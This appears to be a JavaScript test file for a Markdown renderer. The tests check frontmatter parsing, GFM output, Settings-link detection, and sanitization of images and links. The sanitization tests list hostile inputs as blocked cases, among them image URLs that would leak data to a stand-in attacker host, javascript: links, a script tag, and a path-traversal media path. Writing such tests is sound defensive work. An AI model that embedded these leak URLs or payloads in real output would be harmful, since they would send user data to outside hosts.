import test from "node:test";
import assert from "node:assert/strict";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { linkifySettingsPaths, markdownDocument, readOutsideCode, safeMarkdownImageSrc, sameOriginSettingsHash, settingsParts, splitFrontmatter } from "./markdown.mjs";

// Same pipeline MarkdownView uses (the .tsx itself needs a JSX build to import).
const safeImg = ({ src, alt }) => {
  const safeSrc = safeMarkdownImageSrc(src);
  if (!safeSrc) return createElement("span", { className: "markdown-image-fallback" }, alt?.trim() || "External image blocked");
  return createElement("img", { src: safeSrc, alt: alt ?? "" });
};
const html = (md) => renderToStaticMarkup(createElement(ReactMarkdown, { remarkPlugins: [remarkGfm], components: { img: safeImg } }, md));

test("frontmatter yields top-level and extension fields without the body", () => {
  const { meta, body } = splitFrontmatter("---\ntype: Decision\ntitle: \"Keep checks\"\nsupabuild:\n  status: accepted\n  applies_to: [a]\n---\n# Body\n");
  assert.deepEqual(meta, [["type", "Decision"], ["title", "Keep checks"], ["supabuild.status", "accepted"], ["supabuild.applies_to", "[a]"]]);
  assert.equal(body, "# Body\n");
});

test("quoted YAML titles read as their text, not their escaping", () => {
  const { meta } = splitFrontmatter("---\ntitle: 'The thread''s panel'\nother: \"Say \\\"hi\\\"\"\n---\nBody");
  assert.deepEqual(meta, [["title", "The thread's panel"], ["other", 'Say "hi"']]);
});

test("chat text keeps a leading --- block; files still parse frontmatter", () => {
  const chat = markdownDocument("---\nImportant finding\n---\nrest", { frontmatter: false });
  assert.deepEqual(chat.meta, []);
  assert.equal(chat.body, "---\nImportant finding\n---\nrest");
  const file = markdownDocument("---\ntitle: A\n---\nBody");
  assert.deepEqual(file.meta, [["title", "A"]]);
  assert.equal(file.body, "Body");
});

test("omitTitle drops a leading H1 only when it exactly repeats the title", () => {
  const body = (content, options) => markdownDocument(content, options).body;
  assert.equal(body("# Use Postgres\n\nBody", { omitTitle: " Use Postgres " }), "\nBody");
  assert.equal(body("## Use Postgres\n\nBody", { omitTitle: "Use Postgres" }), "## Use Postgres\n\nBody");
  assert.equal(body("# Something else\n\nBody", { omitTitle: "Use Postgres" }), "# Something else\n\nBody");
  assert.equal(body("---\ntitle: Use Postgres\n---\n# Use Postgres\nBody", { omitTitle: "Use Postgres" }), "Body");
  assert.equal(body("# Use Postgres", { omitTitle: "  " }), "# Use Postgres");
});

test("omitTitle also drops a leading title line and the frontmatter title row that repeat the title", () => {
  const view = content => markdownDocument(content, { omitTitle: "Use Postgres" });
  assert.equal(view("Use Postgres\n\nBody").body, "\nBody");
  assert.equal(view("Use Postgres").body, "Use Postgres");
  assert.equal(view("# Use Postgres\n").body, "# Use Postgres\n");
  assert.equal(view("Use Postgres is the default\n\nBody").body, "Use Postgres is the default\n\nBody");
  assert.equal(view("Use Postgres\nfor every service\n\nBody").body, "Use Postgres\nfor every service\n\nBody");
  assert.deepEqual(view("---\ntype: decision\ntitle: Use Postgres\n---\nBody").meta, [["type", "decision"]]);
  assert.deepEqual(view("---\ntitle: Something else\n---\nBody").meta, [["title", "Something else"]]);
});

test("GFM and CommonMark constructs the old hand-rolled parser dropped", () => {
  const cases = [
    ["| A | B |\n| --- | :-: |\n| `x` | a \\| b |", ["<table>", "<th style=\"text-align:center\">B</th>", "<code>x</code>", "a | b"]],
    ["- a\n  - b", ["<li>a\n<ul>\n<li>b</li>"]],
    ["1. first\n   more\n2. second", ["<li>first\nmore</li>"]],
    ["3. three", ["<ol start=\"3\">"]],
    ["> one\n> two", ["<blockquote>\n<p>one\ntwo</p>"]],
    ["- [x] done", ["type=\"checkbox\"", "checked"]],
    ["~~gone~~ ***both*** **use `cargo`**", ["<del>gone</del>", "<em><strong>both</strong></em>", "<strong>use <code>cargo</code></strong>"]],
    ["see https://example.com and ![alt](/api/v1/media/m1)", ["<a href=\"https://example.com\">", "<img src=\"/api/v1/media/m1\" alt=\"alt\"/>"]],
    ["[wiki](https://en.wikipedia.org/wiki/A_(b))", ["href=\"https://en.wikipedia.org/wiki/A_(b)\""]],
    ["~~~\n<b>x</b>\n~~~", ["<pre><code>&lt;b&gt;x&lt;/b&gt;\n</code></pre>"]],
    ["Title\n=====\n\none  \ntwo \\*lit\\*", ["<h1>Title</h1>", "one<br/>", "*lit*"]],
    ["returning `` `Hi` `` and IMG_2025_HDR.heic _em_", ["<code>`Hi`</code>", "IMG_2025_HDR.heic", "<em>em</em>"]],
  ];
  for (const [md, expected] of cases) for (const fragment of expected) assert.ok(html(md).includes(fragment), `${JSON.stringify(md)} -> ${html(md)} lacks ${fragment}`);
});

test("raw HTML and unsafe link schemes are not rendered", () => {
  const out = html("<script>alert(1)</script>\n\ninline <b>x</b>\n\n[x](javascript:alert(1)) [ok](https://a.b)");
  assert.ok(!out.includes("<script") && !out.includes("<b>"), out);
  assert.ok(out.includes("<a href=\"\">x</a>") && out.includes("href=\"https://a.b\""), out);
});

test("a document body drops its leading H1 even when it differs from the title, and starts at H2", async () => {
  const { documentBody } = await import("./markdown.mjs");
  assert.deepEqual(documentBody("# Slack and Teams bots\n\n## Goal\nText"), { heading: "Slack and Teams bots", body: "\n## Goal\nText" });
  assert.deepEqual(documentBody("# Title\n\n# Part one\n## Detail\n```\n# not a heading\n```"),
    { heading: "Title", body: "\n## Part one\n### Detail\n```\n# not a heading\n```" });
  assert.deepEqual(documentBody("Plain body"), { heading: null, body: "Plain body" });
  assert.deepEqual(documentBody("# Only a heading"), { heading: "Only a heading", body: "" });
});

test("a titled body puts the frontmatter title first, so a title fix shows in a diff", async () => {
  const { titledBody } = await import("./markdown.mjs");
  assert.equal(titledBody("---\ntitle: Batch (8 s)\ntype: decision\n---\n## Decision\nWait.\n"), "# Batch (8 s)\n\n## Decision\nWait.\n");
  assert.equal(titledBody("No frontmatter."), "No frontmatter.");
});

test("safeMarkdownImageSrc allows only relative same-origin Studio media paths", () => {
  const allowed = [
    "/api/v1/media/11111111-1111-4111-8111-111111111111",
    "/api/v1/media/11111111-1111-4111-8111-111111111111/preview",
    "/api/v1/media/m1?v=2",
    "/api/v1/threads/11111111-1111-4111-8111-111111111111/screenshots/22222222-2222-4222-8222-222222222222",
    "/m/11111111-1111-4111-8111-111111111111/original/1790000000/abc_DEF-123",
    "/m/11111111-1111-4111-8111-111111111111/preview/1790000000/sig",
  ];
  for (const src of allowed) {
    assert.equal(safeMarkdownImageSrc(src), src, `expected allowed: ${src}`);
  }

  const blocked = [
    "",
    "   ",
    null,
    undefined,
    "https://attacker.example/leak?d=secret",
    "http://attacker.example/pixel.png",
    "//attacker.example/pixel.png",
    "/\\attacker.example/pixel.png",
    "data:image/png;base64,iVBORw0KGgo=",
    "javascript:alert(1)",
    "blob:https://studio.invalid/11111111-1111-4111-8111-111111111111",
    "relative/path.png",
    "/login",
    "/api/v1/threads/11111111-1111-4111-8111-111111111111",
    "/api/v1/media/../../auth/session",
    "/api/v1/media/11111111-1111-4111-8111-111111111111/other",
    "/m/11111111-1111-4111-8111-111111111111/original/not-a-timestamp/sig",
  ];
  for (const src of blocked) {
    assert.equal(safeMarkdownImageSrc(src), null, `expected blocked: ${String(src)}`);
  }
});

test("MarkdownView image override blocks external and protocol-relative images with no <img> tag", () => {
  const external = html("![Secret leak](https://attacker.example/leak?d=token) and ![](//attacker.example/pixel.gif)");
  assert.ok(!external.includes("<img"), `external image must not render <img>: ${external}`);
  assert.ok(external.includes("Secret leak"), `alt fallback missing: ${external}`);
  assert.ok(external.includes("External image blocked"), `default fallback missing: ${external}`);

  const safe = html("![Before screenshot](/api/v1/media/11111111-1111-4111-8111-111111111111/preview)");
  assert.ok(
    safe.includes('<img src="/api/v1/media/11111111-1111-4111-8111-111111111111/preview" alt="Before screenshot"/>'),
    `same-origin Studio media should render <img>: ${safe}`,
  );
});

test("sameOriginSettingsHash detects same-origin Studio Settings links and excludes other links", () => {
  const rootLoc = {
    origin: "https://noodler.tryhamster.dev",
    pathname: "/",
    href: "https://noodler.tryhamster.dev/#system&conversation=conv-1",
  };
  const threadLoc = {
    origin: "https://noodler.tryhamster.dev",
    pathname: "/threads/11111111-1111-4111-8111-111111111111",
    href: "https://noodler.tryhamster.dev/threads/11111111-1111-4111-8111-111111111111",
  };

  // Same-origin Settings links match on `/` or current pathname.
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings", rootLoc), "#settings");
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings?tab=1", rootLoc), "#settings?tab=1");
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/agents", rootLoc), "#settings/agents");
  assert.equal(
    sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/agents?section=updates", rootLoc),
    "#settings/agents?section=updates",
  );
  assert.equal(
    sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/projects/p1/source?export=github", rootLoc),
    "#settings/projects/p1/source?export=github",
  );
  assert.equal(sameOriginSettingsHash("/#settings/agents", rootLoc), "#settings/agents");
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/agents", threadLoc), "#settings/agents");
  assert.equal(
    sameOriginSettingsHash("https://noodler.tryhamster.dev/threads/11111111-1111-4111-8111-111111111111#settings/agents", threadLoc),
    "#settings/agents",
  );

  // Non-settings same-origin links, legacy Releases routes, and invalid `#settings/...` shapes return null.
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/threads/123", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#thread=123", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings-other", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/", rootLoc), null);
  assert.equal(sameOriginSettingsHash(`https://noodler.tryhamster.dev/#settings/${"a/b"}`, rootLoc), null);
  assert.equal(sameOriginSettingsHash(`https://noodler.tryhamster.dev/#settings/${"releases"}`, rootLoc), null);
  assert.equal(sameOriginSettingsHash(`https://noodler.tryhamster.dev/#settings/projects/p1/${"releases"}`, rootLoc), null);
  assert.equal(sameOriginSettingsHash(`https://noodler.tryhamster.dev/#settings/projects/p1/${"unknown"}`, rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/projects/%E0%A4%A/source", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/?foo=1#settings/agents", rootLoc), null);
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/other#settings/agents", rootLoc), null);

  // Cross-origin `#settings/...` links return null.
  assert.equal(sameOriginSettingsHash("https://foundry.tryhamster.com/#settings/agents", rootLoc), null);
  assert.equal(sameOriginSettingsHash("http://noodler.tryhamster.dev/#settings/agents", rootLoc), null);

  // Bare `#fragment` footnote/anchor links return null so MarkdownView scrolls them in place.
  assert.equal(sameOriginSettingsHash("#user-content-fn-1", rootLoc), null);
  assert.equal(sameOriginSettingsHash("#settings/agents", rootLoc), null);

  // Missing location (SSR) or invalid inputs return null.
  assert.equal(sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/agents", null), null);
  assert.equal(sameOriginSettingsHash("", rootLoc), null);
  assert.equal(sameOriginSettingsHash(null, rootLoc), null);

  // Canonical `?tab=models` and `?tab=connections` sub-tab deep links are recognized.
  assert.equal(
    sameOriginSettingsHash("/#settings/instance-inference?tab=models", rootLoc),
    "#settings/instance-inference?tab=models",
  );
  assert.equal(
    sameOriginSettingsHash("https://noodler.tryhamster.dev/#settings/personal-inference?tab=connections", threadLoc),
    "#settings/personal-inference?tab=connections",
  );
});

test("linkifySettingsPaths hyperlinks canonical Settings breadcrumbs and respects Markdown safety", () => {
  assert.equal(
    linkifySettingsPaths("Settings → Instance Inference → Models"),
    "[Settings → Instance Inference → Models](/#settings/instance-inference?tab=models)",
  );
  assert.equal(
    linkifySettingsPaths("Settings → Instance → Inference → Models"),
    "[Settings → Instance → Inference → Models](/#settings/instance-inference?tab=models)",
  );
  assert.equal(
    linkifySettingsPaths("Settings > Personal > Agents"),
    "[Settings > Personal > Agents](/#settings/agents)",
  );
  assert.equal(
    linkifySettingsPaths("Open **Settings → Instance → Web search** now."),
    "Open **[Settings → Instance → Web search](/#settings/web-search)** now.",
  );
  assert.equal(
    linkifySettingsPaths("(see Settings → Personal → Source)."),
    "(see [Settings → Personal → Source](/#settings/personal-source)).",
  );
  assert.equal(
    linkifySettingsPaths("Settings → Personal Inference → Connections"),
    "[Settings → Personal Inference → Connections](/#settings/personal-inference?tab=connections)",
  );
  assert.equal(
    linkifySettingsPaths("Settings → Organization → Business units"),
    "[Settings → Organization → Business units](/#settings/units)",
  );

  // Agents → Webhook routes (longest-match-first, no dangling `→ Webhook`)
  assert.equal(
    linkifySettingsPaths("Settings → Agents → Webhook"),
    "[Settings → Agents → Webhook](/#settings/agents)",
  );
  assert.equal(
    linkifySettingsPaths("Settings → Personal → Agents → Webhook"),
    "[Settings → Personal → Agents → Webhook](/#settings/agents)",
  );
  assert.equal(
    linkifySettingsPaths(
      "Save it under Settings > Agents > Webhook or Settings -> Personal -> Agents -> Webhook.",
    ),
    "Save it under [Settings > Agents > Webhook](/#settings/agents) or [Settings -> Personal -> Agents -> Webhook](/#settings/agents).",
  );

  // Untouched: already-linked, inline code, fenced code blocks, autolinks, project-scoped paths.
  for (const untouched of [
    "[Settings → Personal → Agents](https://example.com/#settings/agents)",
    "[Settings → Personal → Agents][ref]",
    "`Settings → Personal → Agents`",
    "```\nSettings → Personal → Agents\n```",
    "~~~\nSettings → Instance Inference → Models\n~~~",
    "<https://example.com/#settings/agents>",
    "Settings → Project → Source",
  ]) {
    assert.equal(linkifySettingsPaths(untouched), untouched);
  }

  // Idempotent
  const once = linkifySettingsPaths("In Settings → Instance Inference → Models a local endpoint is configured.");
  assert.equal(linkifySettingsPaths(once), once);
});

test("settingsParts gives a plain line's Settings pages as links and keeps every word", () => {
  assert.deepEqual(settingsParts("Open Settings → Personal → Agents, then Settings → Instance → Web search."), [
    { text: "Open " },
    { text: "Settings → Personal → Agents", href: "#settings/agents" },
    { text: ", then " },
    { text: "Settings → Instance → Web search", href: "#settings/web-search" },
    { text: "." },
  ]);
  for (const plain of ["Delivery failed: the disk is full", "**Not** Markdown [here](https://example.com)", "Settings → Project → Source"])
    assert.deepEqual(settingsParts(plain), [{ text: plain }]);
  assert.deepEqual(settingsParts(undefined), []);
});

test("what stands between code ticks is not read as Markdown", () => {
  const read = text => readOutsideCode(text, prose => prose.replace(/[`*_]/g, ""));
  assert.equal(read("Sort by `_id`, then **bold**"), "Sort by _id, then bold");
  assert.equal(read("`__init__` and `**kwargs` and `*.log`"), "__init__ and **kwargs and *.log");
  assert.equal(read("``a ` _b``"), "a ` _b");
  assert.equal(read("```\n_id\n```"), "\n_id\n");
  assert.equal(read("One stray ` tick.\n\nThen *bold* and `_id`"), "One stray  tick.\n\nThen bold and _id");
  assert.equal(read("Cut off at `_i"), "Cut off at i");
});

test("a tick behind a backslash opens no code, and a doubled backslash hides none", () => {
  const read = text => readOutsideCode(text, prose => prose.replace(/[`*_]/g, ""));
  assert.equal(read("\\` then **bold** and `_id`"), "\\ then bold and _id");
  assert.equal(read("\\\\`_id` and **bold**"), "\\\\_id and bold");
  assert.equal(read("\\``_id` and **bold**"), "\\_id and bold");
  assert.equal(read("`C:\\` and **bold** and `_id`"), "C:\\ and bold and _id");
  assert.equal(read("Two ``ticks, then `_id` and **bold**"), "Two ticks, then _id and bold");
});

test("text that looks like the mark for a code's place stays text", () => {
  const read = text => readOutsideCode(text, prose => prose.replace(/[`*_]/g, ""));
  assert.equal(read("\uE00012\uE000"), "\uE00012\uE000");
  assert.equal(read("`x` + \uE0000\uE000"), "x + \uE0000\uE000");
  assert.equal(read("`_id` + \uE0000\uE000 + `\uE0001\uE000`"), "_id + \uE0000\uE000 + \uE0001\uE000");
  assert.equal(read("`icon-\uE000-end`"), "icon-\uE000-end");
  assert.equal(read("`a\uE000b` vs `ab`"), "a\uE000b vs ab");
  assert.equal(read("`\uE000`"), "\uE000");
  assert.equal(read("\\\uE0000\uE000 and `_id`"), "\\\uE0000\uE000 and _id");
  assert.equal(readOutsideCode("`a` and `b`", prose => prose.slice(prose.indexOf("and"))), "and b");
});
